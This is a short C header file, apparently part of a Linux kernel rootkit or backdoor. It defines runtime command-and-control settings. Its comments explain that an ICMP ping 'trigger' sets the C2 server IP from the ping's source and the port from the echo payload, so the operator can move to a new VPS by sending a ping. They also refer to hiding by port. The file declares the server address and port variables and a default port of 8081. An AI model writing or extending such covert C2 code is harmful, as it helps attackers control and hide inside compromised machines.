#ifndef DYN_H
#define DYN_H

#include <linux/types.h>
#include <linux/in.h>

/* Runtime C2 config: set by the ICMP trigger, not compiled in.
 * The trigger takes the receiver IP from the ping source address and the
 * port from the echo payload (ASCII digits).  Hiding only compares ports,
 * so moving to another VPS is: send the ping from the new VPS. */
extern __be32 dyn_srv_ip;   /* last trigger source (network order), 0 = unset */
extern u16    dyn_srv_port; /* last trigger port (host order), 0 = unset */

#define DYN_DEFAULT_PORT 8081

static inline u16 dyn_port(void)
{
    return dyn_srv_port ? dyn_srv_port : DYN_DEFAULT_PORT;
}

#endif
